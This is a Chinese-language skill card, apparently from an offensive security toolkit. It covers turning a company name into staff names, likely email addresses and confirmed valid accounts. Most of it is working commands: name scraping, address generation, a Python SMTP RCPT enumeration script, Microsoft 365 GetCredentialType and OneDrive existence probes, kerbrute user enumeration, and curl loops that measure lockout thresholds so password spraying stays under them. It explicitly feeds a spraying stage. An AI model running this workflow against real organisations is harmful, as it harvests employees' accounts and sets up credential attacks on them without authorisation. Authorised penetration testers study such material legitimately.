---
name: osint-people-mail
aliases: ["只有一个公司名怎么找人", "hr邮箱怎么推人名", "登录页提示账号不存在", "要先列人再打", "公开邮箱能推有效账号"]
description: >-
  手上只有一个单位名、或只有一个 hr@/contact@ 邮箱时的「人 → 邮箱 → 有效账号」链。
  触发：只给公司名、只有一个公开邮箱、要台账但名单是空的、登录页对两个地址回「账号不存在」
  与「密码错误」两种文案、老板说「先列人再打」。产出：带档位的有效账号表 + 该端点锁定阈值
  实测读数，可直接喂给喷洒。
group: recon
chain_stage: ① 信息收集
absorbed:
  - osint-people（人员维：名单采集、姓名与用户名格式化）
  - email-format-inference（12 种企业邮箱格式与判定优先级）
  - kerbrute-enum（Kerberos pre-auth 零锁定枚举）
  - username-anarchy（姓名 → 用户名变体集）
version: 1.0.0
---

# 公司名 → 人名 → 邮箱 → 有效账号

## 一、触发信号

- 输入侧：用户只丢来「XX 有限公司」「XX 医院」，除域名外什么都没有；或只给一个 `hr@xx.com`、`admin@xx.com`。
- 输入侧：要打登录口但手上没有台账；用户说「先列人」「先摸账号」「把员工名单弄出来」。
- 现场侧：登录接口对 `a@x.com` 回「账号不存在」、对 `b@x.com` 回「密码错误」——**这已经是枚举预言机**，本卡负责把它变成全量。
- 现场侧：`dig MX` 有结果但主域 A 记录在 CDN；`_dmarc` 存在说明有企业邮；OWA / `login.microsoftonline.com` / 泛微 / 致远登录页出现。
- 反面信号：目标没有 MX 记录且不接企业邮（纯业务站）→ 名单这条路先放着，转 `api-docs-delta`。

## 二、判据（四档，缺一条就降档）

| 档位 | 门槛（三选一即算） | 记什么 |
|---|---|---|
| `account-confirmed` | ① MTA `RCPT TO` 回 `250` 且**随机地址回 `550`**（非 catch-all）+ 能对上真实在职人名；② `GetCredentialType` 回 `IfExistsResult=0`；③ Kerberos `KDC_ERR_PREAUTH_REQUIRED` | 邮箱 + 命中通道 + 原始回显 |
| `account-unverified` | `250` 接受但 catch-all 未排除；或只有格式推断无服务端确认 | 只进台账，不进报告 |
| `account-hint` | 只有人名名单、只有格式模板、只有 `550`（域名不是目标 MTA） | 记来源 URL + 行号 |
| `account-false-positive` | catch-all 域全 `250`；空壳离职名录；MX 在第三方托管而登录口在另一套 AD | 记排除原因 |

**硬门槛：catch-all 未排除之前，任何 `250` 都不算有效账号。** 锁定阈值也必须给读数才算做完——无读数就喷洒等于拿目标账号赌博。

## 三、命令

### 3.1 名单采集（人先于邮箱）

```bash
# 官方源：团队页 / 招聘页 / 新闻稿 / 招标公告 / 年报 / 专利发明人
curl -sk "https://<TARGET>/about" "https://<TARGET>/joinus" -o /tmp/p.html
grep -oE '[A-Z][a-z]+ [A-Z][a-z]+' /tmp/p.html | sort -u | head -60
grep -oE '[一-龥]{2,4}(经理|总监|主管|工程师|负责人)' /tmp/p.html | sort -u | head -60
# 搜索引擎侧（人+单位组合，命中率高于爬站）：site:linkedin.com/in "XX公司"；"XX公司" filetype:pdf 花名册
# 代码侧：GitHub 提交者邮箱最真
curl -s "https://api.github.com/search/users?q=%22<COMPANY>%22&per_page=50" | jq -r '.items[].login'
# 域名注册人 / 备案（.cn 常有全名 + 手机 + 邮箱）
whois <DOMAIN> | grep -iE "Registrant|Admin Email|Tech Email" | head -8
```

### 3.2 邮箱 12 种格式（John Smith @ acme.com 为例，按企业命中率排序）

```text
 1  john.smith@      2  jsmith@        3  johnsmith@      4  j.smith@
 5  smithj@          6  john_smith@    7  john-smith@     8  john@
 9  smith.john@     10  smith@        11  johns@         12  j.s@ / js@
中文名补充：zhang.san@ / zhangsan@ / zsan@ / san.zhang@ / zhang_san@ / zs@
```

```bash
./username-anarchy -i names.txt > candidates.txt          # 姓名一行一个 First Last
while read f l; do
  for p in "$f.$l" "$f$l" "${f:0:1}$l" "${f:0:1}.$l" "$l$f" "${f}_$l" "$f-$l" "$f" "$l" \
           "$l.$f" "${f:0:1}${l:0:1}" "${f:0:1}"; do echo "$p@<DOMAIN>"; done
done < names2col.txt | sort -u >> candidates.txt
```

**格式必须由 ≥3 个已知真实邮箱反推，不能靠猜**：拿到 `hr@` / `it.support@` / `zhang.san@` 三个样本，就能定「名.姓 + 点分隔 + 全拼」，剩下只是套模板。只有一个 `hr@` 说明不了员工格式（那是职能箱）。

### 3.3 有效账号枚举（零锁定优先，逐级上升）

```bash
# 第 0 级：MX 归属——决定后面走哪条通道
dig +short MX <DOMAIN>; dig +short TXT <DOMAIN>; dig +short TXT _dmarc.<DOMAIN>
```

```bash
# 第 1 级：SMTP RCPT（含 catch-all 判定，必须先跑随机三连）
python3 - <<'PY'
import smtplib, random, string
MX, DOM, FROM = "<MX_HOST>", "<DOMAIN>", "probe@<VPS_DOMAIN>"
def rcpt(a):
    try:
        s = smtplib.SMTP(MX, 25, timeout=15); s.ehlo("probe.<VPS_DOMAIN>"); s.mail(FROM)
        c, m = s.rcpt(a); s.quit(); return c, m.decode(errors="replace")[:80]
    except Exception as e:
        return -1, repr(e)[:80]
rnd = [''.join(random.choice(string.ascii_lowercase) for _ in range(12)) + "@" + DOM for _ in range(3)]
ca = [rcpt(a) for a in rnd]
print("CATCHALL" if sum(1 for c, _ in ca if c == 250) >= 2 else "STRICT", ca)
if sum(1 for c, _ in ca if c == 250) < 2:
    for a in (l.strip() for l in open("candidates.txt")):
        if a: print(a, rcpt(a))
PY
```

```bash
# 第 2 级：M365 账号存在性（IfExistsResult 0=存在 1=不存在 5=联合身份 6=未知）
curl -s -X POST 'https://login.microsoftonline.com/common/GetCredentialType?mkt=zh-CN' \
 -H 'Content-Type: application/json' -d '{"Username":"<USER>@<DOMAIN>","isOtherIdpSupported":true,"checkPhones":false,"isRemoteNGCSupported":true,"isCookieBannerShown":false,"isFidoSupported":true,"originalRequest":"","country":"CN","forceotclogin":false,"isExternalFederationDisallowed":false,"isRemoteConnectSupported":false,"federationFlags":0}' \
 | jq '{IfExistsResult, ThrottleStatus, DomainType}'
# 第 3 级：Kerberos pre-auth（不计登录失败次数，DC 可达时首选）
kerbrute userenum --dc <DC_IP> -d <DOMAIN> users.txt -o /tmp/valid_kerb.txt
#  命中行：VALID USERNAME: 'jsmith@ACME.COM' <KDC_ERR_PREAUTH_REQUIRED>
# 第 4 级：OneDrive/SharePoint 个人站（302=有 404=无，零锁定）
curl -skI "https://<TENANT>-my.sharepoint.com/personal/<user>_<domain>_com/_layouts/15/onedrive.aspx" | head -3
```

### 3.4 喷洒前锁定阈值测量（测完才允许发第一发）

纪律：测阈值只用 ① 不存在的账号 ② 操作员给的测试账号。绝不拿真实高价值账号试锁。

```bash
# (a) 速率层：不存在账号连发 30 发，看 429 / 延迟阶梯 / 验证码
for i in $(seq 1 30); do
  printf '%02d ' $i
  curl -sk -o /dev/null -w '%{http_code} %{time_total}\n' -m 20 --connect-timeout 10 \
   -H 'Content-Type: application/json' \
   -d "{\"username\":\"nosuch$i@<DOMAIN>\",\"password\":\"WrongP@ss$i\"}" "https://<TARGET>/<AUTH_ENDPOINT>"
done
# (b) 账号锁层：测试账号先发 k 次错口令，再发正确口令
for i in $(seq 1 $K); do
  curl -sk -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/json' \
   -d '{"username":"<TESTUSER>","password":"WrongP@ss!'$i'"}' "https://<TARGET>/<AUTH_ENDPOINT>"
done
curl -sk -o /dev/null -w 'after-k %{http_code}\n' -H 'Content-Type: application/json' \
 -d '{"username":"<TESTUSER>","password":"<REAL_PASS>"}' "https://<TARGET>/<AUTH_ENDPOINT>"
# (c) 影子限流：known-good 塞到第 500 位后也失效 → shadow throttle，此时「没限流」的结论是假的
```

| 观测 | 判读 | 喷洒上限 |
|---|---|---|
| 第 k 发开始 `429` / `time_total` 阶梯上升 | soft IP throttle，阈值 = k-1 | 每出口 ≤(k-1) 发/分钟 |
| 第 k 发后正确口令仍成功 | 账号锁定阈值 > k 或未启用 | 每账号 ≤1 发/周期 |
| 第 k 发后正确口令失败、15 分钟后恢复 | hard lockout，阈值 = k | 每账号 ≤1 发/lifetime |
| 出现验证码或 `IfExistsResult` 恒 6 + `ThrottleStatus=1` | captcha / 智能锁定 | 停，改走 Kerberos 通道 |
| known-good 在第 500 位失效 | shadow throttle（最大假阴性） | 速率按 1/10 估 |

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| `account-confirmed` 名单 + 阈值 ≥3 | 单发低速率喷洒 | `credential-attack` / `password-spray-methodology` |
| 格式规则已定（名.姓 + 全拼） | 全量生成 + 复测 | 回本卡 §3.2 → §3.3 |
| 找到 Kerberos DC 可达 | 转域内枚举（AS-REP / 无预认证） | `ad-attack` |
| 命中 OWA / M365 / ADFS 端点 | 走云身份专项 | `m365-entra-attack` |
| 登录页回两类不同文案 | 有源码级枚举预言机 | 本卡 §3.3 直接放大 |
| 邮箱全 `550` 但域名对 | 域名不是目标 MTA | 回 §3.1 重取样本 |

## 五、常见假阴性

1. **catch-all 域上 RCPT 全 `250`** → 判成「全员存在」，是整个链路最贵的错。随机三连必须先跑，`≥2` 个 `250` 即作废该预言机。
2. **25 端口出站被封就断言「目标没开 SMTP」** → 换 587/465，或改走 M365 `GetCredentialType`、Kerberos、OneDrive 三条零锁定通道。
3. **M365 `GetUserRealm` 回同一份 XML** → 已被硬化，不代表无法枚举；改看 `GetCredentialType` 的 `IfExistsResult`。
4. **中文姓名拼音顺序只推一种**（`ming.li@` 漏掉 `li.ming@`）→ 两种都生成；有 `zhang.san@` 这类样本以样本为准。
5. **单一 `hr@` 样本被当成员工格式** → 职能箱与员工箱是两套规则；至少三个人名样本才能定格式。
6. **LinkedIn 名录当在职名单** → 离职者邮箱多半已回收改派，`250` 只说明别名还活着。
7. **只看域名不看 MX 归属** → MX 在第三方托管、登录口在另一套 AD 时，MTA 认的账号不是登录口认的账号。

## 六、清理与留痕

- 目标侧**零落盘**：本卡只做 SMTP 握手、DNS 查询、只读 JSON API，不写对象、不注册账号。
- `MAIL FROM` 用可识别域名（`probe@<VPS_DOMAIN>`），保证对方管理员能追溯到你，不做伪造。
- SMTP 探测必须控速：单 MX 每分钟 ≤30 封，超过会被目标 fail2ban 拉黑，也会把自己的出口 IP 送进 RBL。
- 台账每条写全 `邮箱 / 档位 / 命中通道 / 原始回显 / 采集时间 / 来源 URL`；报告只收 `account-confirmed`。
- 阈值读数单独落 `runs/lockout-<target>-<ts>.txt`，含每发状态码与耗时，供复盘「为什么只敢发一发」。

## 七、与相邻卡的分工

- `passive-recon`：只碰公开源，不做目标侧探测——本卡 §3.3 起是**主动**，噪声预算从这里开始算。
- `cloud-asset-osint`：管域名/桶/存储面，本卡只到「人」为止。
- `waf-id-baseline`：喷洒一发就被 403 / 封禁码挡住时先回那张卡判层，别在本卡这里反复重试。
- `credential-attack`：只管拿名单去打，不负责造名单；本卡产出的是它的输入。
- `asset-takeover`：邮箱域名悬空（MX 指向已关停服务商）时转过去做悬挂判定。
